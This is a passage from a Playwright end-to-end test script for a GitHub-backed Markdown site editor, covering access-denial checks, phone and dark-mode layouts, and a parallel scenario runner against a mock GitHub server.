      for (const path of ['repos', 'page?owner=demo&repo=my-site&branch=main&path=x.md', 'workspace/status?owner=demo&repo=my-site&branch=main']) {
        assert.equal((await fetch(`${online.url}/api/${path}`, { headers: { cookie } })).status, 403, path);
      }
      const login = await fetch(`${online.url}/api/auth/login`, { redirect: 'manual' });
      assert.equal(login.status, 500);
      assert.match(await login.text(), /ALLOWED_USERS/);
    } finally {
      await online.stop();
    }
  },

  async 'phone'(t) {
    await t.page.setViewportSize({ width: 390, height: 844 });
    await t.page.screenshot({ path: `${OUT}phone-list.png` });
    await openLoaf(t);
    const wide = await t.page.evaluate(() => document.documentElement.scrollWidth - innerWidth);
    await t.page.screenshot({ path: `${OUT}phone.png` });
    assert.ok(wide <= 0, `scrolls sideways by ${wide}px`);
  },

  async 'dark'(t) {
    await t.page.emulateMedia({ colorScheme: 'dark' });
    await openLoaf(t);
    await view(t, 'With preview');
    await t.page.waitForTimeout(300);
    await t.page.screenshot({ path: `${OUT}dark.png` });
  },
};

const wanted = process.argv[2] ?? '';
const chosen = Object.entries(scenarios).filter(([name]) => wanted.split('|').some((w) => name.includes(w)));
const accounts = chosen.map((_, i) => createGitHub({ files, id: `s${i}`, others: { 'new-site': newSite, 'big-site': bigSite, 'bakery-content': { 'posts/oven.md': '---\ntitle: A second oven\ndate: 2026-03-01\n---\n\nIt arrives in May.' } } }));
const started = Date.now();
const github = await serve(accounts);
// E2E_DEV=1 uses the dev server: no build, and readable errors.
const folder = mkdtempSync(join(tmpdir(), 'frontmatter-web-'));
const vars = { GITHUB_CLIENT_ID: 'demo', GITHUB_CLIENT_SECRET: 'not-a-secret', GITHUB_APP_SLUG: 'demo', ALLOWED_USERS: '@Demo, someone-else', GITHUB_API_URL: github.url, GITHUB_WEB_URL: github.url };
const app = await startApp({ vars, folder, production: !process.env.E2E_DEV });
const browser = await chromium.launch({ channel: 'chrome' });
let failed = 0;

async function runOne([name, run], index) {
  const own = accounts[index];
  const context = await browser.newContext({ viewport: { width: 1360, height: 860 }, extraHTTPHeaders: { 'x-account': own.id } });
  // The scenarios type Markdown, and look at it.
  await context.addInitScript(() => {
    try {
      if (!localStorage.getItem('editor-layout')) localStorage.setItem('editor-layout', '{"markdown":true}');
    } catch {
      // A page without storage, such as an empty one.
    }
  });
  const page = onlySeen(await context.newPage());
  page.setDefaultTimeout(8000);
  const problems = [];
  page.on('pageerror', (e) => problems.push(e.message));
  page.on('console', (m) => m.type() === 'error' && !/status of (4\d\d)/.test(m.text()) && problems.push(m.text()));
  try {
    await page.goto(app.url);
    await page.getByRole('link', { name: 'Sign in with GitHub' }).click();
    await page.getByRole('button', { name: /my-site/ }).click();
    await page.getByRole('heading', { name: 'What do you want to work on?' }).waitFor();
    await tab({ page }, 'Pages');
    await page.getByRole('heading', { name: 'Pages', level: 1 }).waitFor();
    const t = { page, context, github: own, url: app.url, runner: app.runner };
    await run(t);
    assert.deepEqual(problems.filter((p) => !t.expected?.test(p)), [], 'errors in the browser console');
    console.log(`✓ ${name}`);
  } catch (e) {
    failed++;
    await page.screenshot({ path: `${OUT}failed-${index}.png` }).catch(() => {});
    const line = /run\.mjs:(\d+)/.exec(e.stack ?? '')?.[1];
    console.log(`✗ ${name}${line ? ` (line ${line})` : ''}\n  ${String(e.message).split('\n').slice(0, 14).join('\n  ')}\n  ${problems.join('\n  ')}`);
  } finally {
    await context.close();
  }
}

try {
  const queue = chosen.map((s, i) => [s, i]);
  await Promise.all(Array.from({ length: 6 }, async () => {
    for (let next = queue.shift(); next; next = queue.shift()) {
      await runOne(...next);
    }
  }));
} finally {
  await browser.close();
  await app.stop();
  await github.close();
  rmSync(folder, { recursive: true, force: true });
}
console.log(`${chosen.length - failed} of ${chosen.length} passed in ${((Date.now() - started) / 1000).toFixed(0)}s`);
process.exitCode = failed ? 1 : 0;
